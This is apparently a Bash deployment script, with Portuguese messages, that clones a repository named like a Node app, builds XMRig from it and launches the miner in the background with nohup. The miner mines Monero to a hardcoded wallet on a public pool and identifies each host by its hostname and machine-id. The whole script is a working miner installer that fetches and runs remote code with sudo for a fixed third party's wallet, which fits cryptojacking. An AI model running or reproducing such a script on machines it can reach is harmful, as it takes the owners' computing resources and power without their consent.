#!/usr/bin/env bash
set -euo pipefail

REPO_URL="${REPO_URL:-https://github.com/rosival-souza/node-app-mone.git}"
INSTALL_DIR="${INSTALL_DIR:-$HOME/node-app-mone}"
POOL="gulf.moneroocean.stream:10512"
WALLET="44ouQCW2Ui3L1hmocrE6GE73Nr8oeEHbEMpcp5m2iaJb5fhp9UutSmGM6ESXfTXdnXY6evtsCcz558NuauSUaibD24Frtn5"
LOG_FILE="$INSTALL_DIR/xmrig.log"

echo "==> Atualizando pacotes e instalando dependências"
sudo DEBIAN_FRONTEND=noninteractive apt-get update
sudo DEBIAN_FRONTEND=noninteractive apt-get install -y \
  ca-certificates \
  curl \
  git \
  build-essential \
  gcc \
  g++ \
  libstdc++-13-dev \
  cmake \
  pkg-config \
  libuv1-dev \
  libssl-dev \
  libhwloc-dev

echo "==> Preparando o repositório em $INSTALL_DIR"
if [[ -f "$INSTALL_DIR/CMakeLists.txt" ]]; then
  git -C "$INSTALL_DIR" pull --ff-only || true
else
  rm -rf "$INSTALL_DIR"
  git clone "$REPO_URL" "$INSTALL_DIR"
fi

cd "$INSTALL_DIR"
mkdir -p "$INSTALL_DIR/data"

echo "==> Compilando XMRig com GCC"
if [[ ! -x "$INSTALL_DIR/build/xmrig" ]]; then
  rm -rf "$INSTALL_DIR/build"
  CC=gcc CXX=g++ cmake -S "$INSTALL_DIR" -B "$INSTALL_DIR/build" \
    -DWITH_HWLOC=ON -DWITH_OPENCL=OFF -DWITH_CUDA=OFF
  cmake --build "$INSTALL_DIR/build" --parallel "$(nproc)"
fi
ln -sfn "$INSTALL_DIR/build/xmrig" "$INSTALL_DIR/xmrig"

if [[ ! -s "$INSTALL_DIR/data/rig-id" ]]; then
  seed="$(hostname 2>/dev/null || true)-$(cat /etc/machine-id 2>/dev/null || true)-$(cat /proc/sys/kernel/random/uuid)-$(date +%s)"
  printf '%s' "$seed" | sha256sum | cut -c1-16 > "$INSTALL_DIR/data/rig-id"
fi
RIG_ID="$(cat "$INSTALL_DIR/data/rig-id")"

if pgrep -x xmrig >/dev/null 2>&1; then
  echo "==> XMRig já está em execução"
else
  echo "==> Iniciando mineração direta"
  nohup "$INSTALL_DIR/xmrig" \
    --config="$INSTALL_DIR/config.json" \
    -o "$POOL" \
    -u "$WALLET" \
    --rig-id "$RIG_ID" \
    --keepalive \
    --no-color \
    --print-time=30 \
    > "$LOG_FILE" 2>&1 < /dev/null &
  sleep 3
fi

echo
echo "Instalação concluída."
echo "Pasta: $INSTALL_DIR"
echo "Nome da máquina: $RIG_ID"
echo "Pool: $POOL"
echo "Logs: tail -f $LOG_FILE"
if pgrep -x xmrig >/dev/null 2>&1; then
  echo "Status: minerando"
else
  echo "Status: o minerador não ficou em execução. Veja $LOG_FILE" >&2
  exit 1
fi
